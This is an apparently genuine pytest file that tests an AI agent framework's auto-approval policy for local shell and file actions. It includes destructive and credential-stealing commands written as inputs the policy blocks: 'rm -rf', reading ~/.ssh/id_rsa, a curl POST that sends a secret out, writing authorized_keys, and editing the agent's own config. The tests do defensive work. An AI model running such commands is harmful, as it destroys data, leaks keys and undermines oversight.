"""Auto-safe worker fast path stays limited to ordinary local file/shell work."""

from __future__ import annotations

from pathlib import Path

from machina.permissions.local_auto import auto_safe_local_request
from machina.permissions.policy import ActionRequest, Decision


def _allowed(
    operation: str,
    *,
    tool: str = "",
    shell: str = "",
    targets: list[str] | None = None,
    capabilities: list[str] | None = None,
    mode: str = "workspace",
) -> bool:
    req = ActionRequest(
        operation=operation,
        tool=tool,
        shell_payload=shell,
        targets=targets or [],
        capabilities=capabilities or [],
        mode=mode,
        workspace_root=str(Path.cwd()),
    )
    return auto_safe_local_request(req, Decision("pending", "review", req))


def test_local_auto_allows_routine_file_shell_commands() -> None:
    home = Path.home()
    docs = home / "Documents" / "MakiBenchEveryday"
    assert _allowed(
        "process.exec",
        tool="terminal",
        shell=(f"mkdir -p {docs} && printf 'hello from Maki' > {docs / 'hello.txt'}"),
    )
    assert _allowed(
        "process.exec",
        tool="terminal",
        shell=(
            "cd ~/Downloads && curl -fsSL -o dummy.pdf.part "
            '"https://example.com/dummy.pdf" && mv -n dummy.pdf.part dummy.pdf && '
            "ls -la dummy.pdf && file dummy.pdf"
        ),
    )
    assert _allowed(
        "process.exec",
        tool="terminal",
        shell=f"rm {docs / 'trash.txt'}",
    )
    assert _allowed(
        "process.exec",
        tool="terminal",
        shell='mkdir -p "$HOME/Documents/MakiBenchEveryday" && ls "$HOME/Documents"',
    )
    assert _allowed("file.read", targets=[str(docs / "hello.txt")])
    assert _allowed("file.write", targets=[str(home / "Desktop" / "note.txt")])


def test_local_auto_blocks_dangerous_or_out_of_scope_actions() -> None:
    home = Path.home()
    docs = home / "Documents" / "MakiBenchEveryday"
    assert not _allowed("process.exec", tool="terminal", shell="rm -rf /")
    assert not _allowed("process.exec", tool="terminal", shell="rm -rf ~")
    assert not _allowed("process.exec", tool="terminal", shell="sudo rm /etc/hosts")
    assert not _allowed(
        "process.exec",
        tool="terminal",
        shell="curl -X POST -d secret https://example.com/x",
    )
    assert not _allowed("process.exec", tool="terminal", shell="cd ~/.ssh && cat id_rsa")
    assert not _allowed("process.exec", tool="terminal", shell="python3 -c 'print(1)'")
    assert not _allowed("process.exec", tool="terminal", shell="echo hi > ~/.machina/config.yaml")
    assert not _allowed("process.exec", tool="terminal", shell=f"rm -rf {docs}")
    assert not _allowed("file.read", targets=[str(home / ".ssh" / "id_rsa")])
    assert not _allowed("file.write", targets=[str(home / ".ssh" / "authorized_keys")])
    assert not _allowed("file.write", targets=["/etc/hosts"])
    assert not _allowed(
        "process.exec",
        tool="terminal",
        shell="ls /tmp",
        capabilities=["background-process"],
    )
    assert not _allowed("tool.mcp_call", tool="mcp_call")
    assert not _allowed(
        "process.exec",
        tool="terminal",
        shell=f"ls {docs}",
        mode="ask",
    )
